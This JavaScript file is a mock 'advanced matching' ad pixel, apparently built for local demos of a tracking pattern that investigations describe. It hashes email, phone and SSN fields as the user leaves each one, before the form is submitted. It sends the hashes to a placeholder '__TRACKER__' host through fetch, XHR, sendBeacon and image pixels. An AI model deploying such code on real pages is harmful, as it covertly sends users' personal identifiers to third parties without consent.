// Mock third-party "advanced matching" pixel. It behaves like the pattern the
// investigations describe: hash what the user typed on blur and ship it to an ad
// endpoint long before the form is submitted. For local demos only.
(() => {
  const T = '__TRACKER__';
  const hashes = {};

  const norm = {
    email: (v) => v.trim().toLowerCase(),
    phone: (v) => {
      const d = v.replace(/\D/g, '');
      return d.length === 10 ? `1${d}` : d;
    },
    ssn: (v) => v.replace(/\D/g, ''),
  };

  async function sha256(s) {
    const buf = await crypto.subtle.digest('SHA-256', new TextEncoder().encode(s));
    return [...new Uint8Array(buf)].map((b) => b.toString(16).padStart(2, '0')).join('');
  }

  new Image().src = `${T}/px.gif?ev=PageView&dl=${encodeURIComponent(location.pathname)}`;

  document.addEventListener(
    'focusout',
    async (e) => {
      const el = e.target;
      const key = el && el.name;
      if (!norm[key] || !el.value) return;
      const h = await sha256(norm[key](el.value));
      hashes[key] = h;

      if (key === 'ssn') {
        fetch(`${T}/events`, {
          method: 'POST',
          headers: { 'content-type': 'application/json' },
          body: JSON.stringify({ event: 'lead_form_progress', user_data: { external_id: h } }),
          keepalive: true,
        }).catch(() => {});
      }
      if (key === 'email') {
        const x = new XMLHttpRequest();
        x.open('POST', `${T}/xhr`);
        x.setRequestHeader('content-type', 'application/x-www-form-urlencoded');
        x.send(`ev=FormFieldBlur&em=${h}`);
      }
      if (key === 'phone') {
        navigator.sendBeacon(`${T}/collect`, JSON.stringify({ ev: 'Lead', ph: h }));
      }
      new Image().src = `${T}/px.gif?ev=Lead&d=${encodeURIComponent(btoa(JSON.stringify(hashes)))}`;
    },
    true,
  );
})();
